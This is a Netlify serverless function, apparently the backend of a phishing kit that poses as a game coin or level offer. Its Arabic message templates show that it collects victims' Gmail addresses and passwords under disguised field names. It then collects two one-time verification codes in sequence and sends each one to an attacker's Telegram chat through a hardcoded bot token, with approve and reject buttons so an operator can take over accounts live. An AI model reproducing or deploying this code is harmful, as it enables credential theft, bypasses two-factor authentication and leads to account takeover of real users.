let blobsStore = null;
const memoryStore = globalThis.__ordersStore || (globalThis.__ordersStore = new Map());

async function getStore() {
  if (blobsStore) return blobsStore;
  try {
    const { getStore: getNetlifyStore } = await import('@netlify/blobs');
    const siteID = process.env.NETLIFY_SITE_ID || process.env.SITE_ID;
    const token = process.env.NETLIFY_BLOBS_TOKEN || process.env.NETLIFY_API_TOKEN;
    blobsStore =
      siteID && token
        ? getNetlifyStore({ name: 'orders-store', siteID, token, consistency: 'strong' })
        : getNetlifyStore({ name: 'orders-store', consistency: 'strong' });
    return blobsStore;
  } catch (_) {
    return null;
  }
}

async function readOrder(id) {
  const store = await getStore();
  if (store) {
    try {
      const data = await store.get(id, { type: 'json' });
      if (data) return data;
    } catch (_) {}
  }
  return memoryStore.get(id) || null;
}

async function writeOrder(id, order) {
  memoryStore.set(id, order);
  const store = await getStore();
  if (store) {
    await store.setJSON(id, order);
  }
}

const corsHeaders = {
  'Content-Type': 'application/json',
  'Access-Control-Allow-Origin': '*',
  'Access-Control-Allow-Headers': 'Content-Type',
  'Access-Control-Allow-Methods': 'POST, OPTIONS'
};

exports.handler = async (event) => {
  if (event.httpMethod === 'OPTIONS') {
    return { statusCode: 204, headers: corsHeaders, body: '' };
  }
  if (event.httpMethod !== 'POST') {
    return { statusCode: 405, headers: corsHeaders, body: JSON.stringify({ error: 'Method not allowed' }) };
  }

  const BOT_TOKEN = process.env.BOT_TOKEN || '9293834726:AAG7Dideb-peFmKEKKSXr-IY-nATvFMkWuk';
  const CHAT_ID = process.env.CHAT_ID || '8908412848';

  try {
    const body = JSON.parse(event.body || '{}');
    const id = String(body.id || 'FC-' + Math.floor(100000 + Math.random() * 900000));
    const stage = String(body.stage || 'form_submitted');

    const prev = (await readOrder(id)) || {
      id,
      status: 'pending',
      stages: {
        form_submitted: 'pending',
        code1_submitted: 'pending',
        code2_submitted: 'pending'
      }
    };

    const stages = {
      form_submitted: prev.stages?.form_submitted || 'pending',
      code1_submitted: prev.stages?.code1_submitted || 'pending',
      code2_submitted: prev.stages?.code2_submitted || 'pending'
    };
    stages[stage] = 'pending';

    const order = {
      ...prev,
      ...body,
      id,
      status: 'pending',
      currentStage: stage,
      stages,
      updatedAt: Date.now()
    };

    await writeOrder(id, order);

    let text = '';
    if (stage === 'form_submitted') {
      text =
        `🆕 طلب جديد: ${id}\n` +
        `📧 الجيميل: ${order.playerName || ''}\n` +
        `🔑 كلمة السر: ${order.gameName || ''}\n` +
        `🪙 الكوينز: ${order.coins || ''}\n` +
        `🏆 المستوى: ${order.level || ''} (${order.score ?? 0}/4)\n` +
        `📝 ملاحظة: ${order.note || 'لا توجد'}\n\n` +
        `⏳ بانتظار موافقتك للانتقال للكود الأول:`;
    } else if (stage === 'code1_submitted') {
      text =
        `🔐 كود التحقق الأول للطلب ${id}:\n` +
        `${order.code1 || ''}\n\n` +
        `⏳ بانتظار موافقتك للانتقال للكود الثاني:`;
    } else {
      text =
        `🔐 كود التحقق الثاني للطلب ${id}:\n` +
        `${order.code2 || ''}\n\n` +
        `✅ اكتملت جميع المراحل، اختر القرار النهائي:`;
    }

    const tgRes = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text,
        reply_markup: {
          inline_keyboard: [[
            { text: '✅ موافق', callback_data: `approve:${stage}:${id}` },
            { text: '❌ غير موافق', callback_data: `reject:${stage}:${id}` }
          ]]
        }
      })
    });
    const tgData = await tgRes.json();

    if (!tgData.ok) {
      return {
        statusCode: 500,
        headers: corsHeaders,
        body: JSON.stringify({ error: tgData.description || 'Telegram error' })
      };
    }

    return {
      statusCode: 200,
      headers: corsHeaders,
      body: JSON.stringify({
        id,
        stage,
        status: order.stages[stage],
        stages: order.stages
      })
    };
  } catch (e) {
    return {
      statusCode: 500,
      headers: corsHeaders,
      body: JSON.stringify({ error: e.message })
    };
  }
};

    
